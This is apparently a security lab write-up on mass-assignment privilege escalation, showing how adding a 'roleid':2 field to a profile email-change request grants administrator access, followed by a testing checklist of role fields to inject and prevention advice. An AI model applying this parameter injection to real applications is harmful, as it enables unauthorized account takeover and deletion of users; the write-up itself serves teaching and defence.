## Lab Overview

**Vulnerability:** User Role Can Be Modified in User Profile

**Category:** Vertical Privilege Escalation / Mass Assignment / Parameter-based Access Control

---

# Goal

Modify the user role to gain administrator privileges and delete the user **Carlos**.

---

# Recon

The application provided valid credentials:

```text
Username: wiener
Password: peter
```

The administrator panel was discovered at:

```http
GET /admin
```

The admin role used:

```json
{
 "roleid": 2
}
```

The normal user role:

```json
{
 "roleid": 1
}
```

The goal was to change Wiener's role from:

```text
roleid=1
```

to:

```text
roleid=2
```

---

# Recon

The profile update endpoint was identified:

```http
POST /my-account/change-email
```

The response contained user information:

```json
{
  "username": "wiener",
  "email": "wiener@we.com",
  "apikey": "<api-key>",
  "roleid": 1
}
```

The response revealed a sensitive field:

```text
roleid
```

This indicated that the application was exposing and processing internal user attributes.

---

# Exploitation

The request was modified by adding the privileged field:

Original:

```json
{
  "username": "wiener",
  "email": "wiener@we.com"
}
```

Modified:

```json
{
  "username": "wiener",
  "email": "wiener@we.com",
  "apikey": "<api-key>",
  "roleid": 2
}
```

The server accepted the additional parameter and updated the user's role.

---

# Result

After changing:

```text
roleid=1
```

to:

```text
roleid=2
```

the user gained administrator privileges.

Access was granted to:

```http
GET /admin
```

The admin panel was accessed, and the user **Carlos** was deleted successfully.

---

# Root Cause

The application suffered from **Mass Assignment**.

It allowed users to modify internal attributes that should not be controlled by the client.

The server accepted:

```json
{
 "roleid":2
}
```

without checking whether the user was allowed to change their own role.

---

# Vulnerability Flow

Normal:

```text
User Profile Update

↓

roleid = 1

↓

Normal User
```

Attack:

```text
Add roleid=2

↓

Role Updated

↓

Administrator

↓

Access /admin

↓

Delete Carlos
```

---

# Testing Methodology

When testing profile update endpoints:

1. Capture update requests.
    
2. Analyze JSON parameters.
    

Look for sensitive fields:

```text
role
roleid
isAdmin
admin
permission
privilege
```

3. Add hidden fields:
    

Example:

```json
{
 "email":"test@test.com",
 "roleid":2
}
```

4. Check whether the server updates restricted attributes.
    

---

# Impact

Successful exploitation can allow attackers to:

- Escalate privileges.
    
- Become administrators.
    
- Access restricted functionality.
    
- Modify other users.
    
- Fully compromise the application.
    

---

# Prevention

- Never allow users to modify sensitive attributes.
    
- Use allowlists for editable profile fields.
    
- Separate user-controlled data from internal authorization fields.
    
- Enforce server-side authorization checks.
    

Example:

Allowed:

```text
email
name
phone
```

Not allowed:

```text
roleid
isAdmin
permissions
```

---

# Key Takeaways

- Profile update endpoints are common targets for Mass Assignment.
    
- Any hidden JSON field should be tested.
    
- Adding `roleid`, `isAdmin`, or similar parameters may lead to privilege escalation.
    
- Authorization fields must always be controlled by the server.